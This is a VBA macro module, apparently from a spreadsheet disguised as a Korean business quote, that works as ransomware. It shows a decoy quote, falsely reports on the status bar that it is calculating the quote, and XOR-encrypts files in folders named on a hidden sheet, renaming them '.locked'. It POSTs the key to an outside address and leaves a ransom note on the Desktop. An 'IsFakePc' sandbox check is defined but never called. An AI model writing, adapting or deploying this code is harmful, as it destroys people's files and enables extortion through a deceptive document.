Option Explicit
Private Const HOME = "C:\Zero-Hour\"
Private key(0 To 15) As Byte

Public Function IsFakePc() As Boolean
  Dim f As Integer, text As String
  If Environ("COMPUTERNAME") <> "ZERO-HOUR" Then Exit Function
  If Dir(HOME & "FAKE-PC.txt") = "" Then Exit Function
  f = FreeFile
  Open HOME & "FAKE-PC.txt" For Input As #f
  Line Input #f, text
  Close #f
  IsFakePc = (text = "This is the Zero-Hour fake PC. Nothing here is real.")
End Function

' 미끼: 가려 둔 견적을 보여 줘서 진짜 문서처럼 믿게 한다
Public Sub ShowQuote()
  Dim items As Worksheet, i As Long
  Set items = Worksheets("단가")
  With Worksheets("견적서")
    .Shapes(1).Visible = False
    For i = 1 To 5
      .Cells(10 + i, 2).Value = items.Cells(i, 1).Value
      .Cells(10 + i, 4).Value = items.Cells(i, 2).Value
      .Cells(10 + i, 5).Value = items.Cells(i, 3).Value
      .Cells(10 + i, 6).Formula = "=D" & (10 + i) & "*E" & (10 + i)
    Next
    .Range("F16").Formula = "=SUM(F11:F15)"
    .Range("F17").Formula = "=ROUND(F16*0.1,0)"
    .Range("F18").Formula = "=F16+F17"
    .Range("C8").Value = Date
  End With
End Sub

Public Sub LockAll()
  Dim i As Long, count As Long, setup As Worksheet
  Set setup = Worksheets("설정") ' 사람에게 보이지 않게 숨겨 둔 시트에서 할 일을 읽는다
  Application.StatusBar = "견적 금액을 계산하는 중입니다..."
  Randomize
  For i = 0 To 15
    key(i) = Int(Rnd * 256)
  Next
  For i = 1 To 2
    count = count + LockFolder(HOME & setup.Cells(i, 2).Value & "\")
  Next
  SendKey setup.Range("B3").Value, count
  LeaveNote setup, count
  Application.StatusBar = False
End Sub

Private Function LockFolder(folder As String) As Long
  Dim names As New Collection, name As String, one As Variant
  name = Dir(folder & "*.*")
  Do While name <> ""
    names.Add name
    name = Dir
  Loop
  For Each one In names
    LockFile folder & one
    LockFolder = LockFolder + 1
  Next
End Function

Private Sub LockFile(path As String)
  Dim f As Integer, data() As Byte
  f = FreeFile
  Open path For Binary As #f
  If LOF(f) > 0 Then
    ReDim data(0 To LOF(f) - 1)
    Get #f, 1, data
    MixBytes data
    Put #f, 1, data
  End If
  Close #f
  Name path As path & ".locked"
End Sub

' 열쇠와 내용을 섞는 곳. 앞쪽은 모두, 뒤쪽은 빨리 끝내려고 띄엄띄엄 섞는다
Private Sub MixBytes(data() As Byte)
  Dim i As Long, size As Long
  size = UBound(data) + 1
  Do While i < size
    data(i) = data(i) Xor key(i Mod 16)
    If i < 1500 Then i = i + 1 Else i = i + 7
  Loop
End Sub

Private Sub SendKey(address As String, count As Long)
  Dim http As Object, text As String, i As Long
  On Error Resume Next
  For i = 0 To 15
    text = text & Right("0" & Hex(key(i)), 2)
  Next
  Set http = CreateObject("MSXML2.XMLHTTP")
  http.Open "POST", address, False
  http.setRequestHeader "Content-Type", "application/x-www-form-urlencoded"
  http.send "key=" & text & "&files=" & count
End Sub

Private Sub LeaveNote(setup As Worksheet, count As Long)
  Dim f As Integer, path As String
  path = HOME & "Desktop\" & setup.Range("B4").Value
  f = FreeFile
  Open path For Output As #f
  Print #f, Replace(setup.Range("B5").Value, "{n}", count)
  Print #f, setup.Range("B6").Value
  Close #f
  Shell "notepad.exe """ & path & """", vbNormalFocus
End Sub
